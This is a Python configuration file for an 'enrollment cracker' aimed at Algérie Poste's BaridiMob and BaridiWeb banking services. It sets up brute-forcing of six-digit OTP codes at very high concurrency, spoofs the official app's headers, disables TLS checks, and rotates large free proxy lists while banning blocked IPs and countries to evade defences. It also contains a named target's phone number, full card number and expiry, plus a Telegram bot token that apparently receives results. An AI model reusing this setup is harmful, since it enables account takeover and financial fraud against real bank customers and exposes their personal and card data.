# enrollment_cracker/config.py
import os
import ssl

# SSL Context (Unverified)
SSL_CTX = ssl.create_default_context()
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE

# ===== TARGETS =====
MOBILE_API_URL = "https://baridimob.poste.dz/mobilebank/service/enrollment/nextStep"
MOBILE_API_CAPABILITIES_URL = "https://baridimob.poste.dz/mobilebank/service/serverCapabilities"
MOBILE_API_BASE = "https://baridimob.poste.dz"
WEB_TARGET_URL = "https://baridiweb.poste.dz/rb/web/pages/enroll.xhtml"
TARGET_URL = WEB_TARGET_URL

# ===== MOBILE API HEADERS =====
MOBILE_HEADERS = {
    'Accept': 'application/json, application/*+json',
    'Content-Type': 'application/x-www-form-urlencoded',
    'Spec-Revision': '29200428', # Updated spec revision to match working logs
    'Platform': 'android',
    'Accept-Language': 'fr-FR,en-US;q=0.9',
    'Host': 'baridimob.poste.dz',
    'Connection': 'Keep-Alive',
    'Accept-Encoding': 'identity',
    'X-Requested-With': 'dz.poste.baridimob', # Identify as the app
}

# Load Mobile API User Agents from file for massive variety
MOBILE_API_USER_AGENTS_FILE = os.path.join(os.path.dirname(__file__), "user_agents.txt")
MOBILE_API_USER_AGENTS = [
    # Samsung S23
    "Dalvik/2.1.0 (Linux; U; Android 13; SM-S918B Build/TP1A.220624.014)",
    "Dalvik/2.1.0 (Linux; U; Android 13; SM-S911B Build/TP1A.220624.014)",
]

if os.path.exists(MOBILE_API_USER_AGENTS_FILE):
    with open(MOBILE_API_USER_AGENTS_FILE, "r", encoding="utf-8") as f:
        extra_uas = [line.strip() for line in f if line.strip()]
        if extra_uas:
            MOBILE_API_USER_AGENTS = extra_uas

# ===== PERFORMANCE =====
CONCURRENCY = 5000 # Default start, SystemMonitor will scale up

# Logging
VERBOSE = False  # Set to False for maximum performance
SHOW_COUNTRY_INFO = False # Reduced noise
PROCESSES = os.cpu_count() or 4
TIMEOUT = 30
MAX_RETRIES = 50

# ===== PROXY SETTINGS =====
WORKING_PROXIES_FILE = "workingproxys.txt"
DEAD_PROXIES_FILE = "deadproxies.txt"
BLACKLISTED_PROXIES_FILE = "blacklistedproxies.txt"
BLACKLISTED_IPS_FILE = "logs/blacklisted_ips.txt"
BLACKLISTED_COUNTRIES_FILE = "logs/blacklisted_countries.txt"
MIN_WORKING_PROXIES = 10        # Start attack after this many verified (reduced for faster start)
SOURCE_BAN_THRESHOLD = 0.30     # Ban source if 30% proxies are dead
SOURCE_BAN_DURATION = 86400      # Ban duration in seconds (24 hours)
PROXY_REFRESH_INTERVAL = 300    # Re-fetch every 5 minutes
PROXY_CHECK_TIMEOUT = 10         # Timeout for proxy verification
SOURCE_STATS_FILE = os.path.join("logs", "source_stats.json")
IP_BAN_THRESHOLD = 3             # Ban IP after 3 consecutive 403s
COUNTRY_BAN_THRESHOLD = 10       # Ban country after 10 IPs from it get 403

# ===== OTP CRACKER CONFIG =====
# Updated with user credentials
OTP_TARGET_PHONE = "0793192373"
OTP_TARGET_CARD = "6280703143363791"
OTP_TARGET_EXPIRY = "12/29" 
OTP_CONCURRENCY = 5000
OTP_RANGE_START = 0
OTP_RANGE_END = 999999
ACCOUNTS_URL = "https://baridimob.poste.dz/mobilebank/service/accounts"

# ===== NOTIFICATION CREDENTIALS (fill in later) =====
TELEGRAM_BOTS = [
    {"token": "7959759209:AAE7FpLaMDBK7SSoW9esH03-11FW9Fc2elE", "chat_id": "7718954347"},
]
DISCORD_WEBHOOKS = []

# ===== PROXY SOURCES =====
# Expanded free proxy sources for maximum coverage
HTTP_PROXY_SOURCES = [
    # Algeria-specific sources
    "https://proxylist.geonode.com/api/proxy-list?limit=500&page=1&sort_by=lastChecked&sort_type=desc&country=DZ&protocols=http%2Chttps",
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=DZ&ssl=all",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/DZ.txt",
    
    # Global high-quality sources
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/saisuiu/Lionkings-Http-Proxys-Proxies/main/free.txt",
    "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/proxies.txt",
    "https://raw.githubusercontent.com/UserR3X/proxy-list/main/online/http.txt",
    "https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/http.txt",
]

SOCKS4_PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks4&timeout=10000&country=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks4.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
]

SOCKS5_PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5&timeout=10000&country=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
]

PROXY_SOURCES = HTTP_PROXY_SOURCES + SOCKS4_PROXY_SOURCES + SOCKS5_PROXY_SOURCES

# ===== USER AGENTS =====
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
]

# ===== MULTI-SESSION CONFIG =====
SESSIONS_PER_WORKER = 50
SESSION_ROTATION_INTERVAL = 200
